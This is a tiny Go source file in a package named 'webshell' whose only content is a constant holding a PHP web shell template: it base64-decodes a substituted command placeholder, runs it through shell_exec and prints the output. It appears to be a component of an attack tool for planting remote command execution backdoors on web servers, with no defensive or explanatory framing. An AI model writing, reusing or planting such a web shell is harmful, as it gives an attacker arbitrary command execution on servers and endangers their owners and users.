package webshell

const phpShell = `<?php
$cmd = base64_decode("@CMD@");
$out = shell_exec($cmd . " 2>&1");
echo $out;
?>`
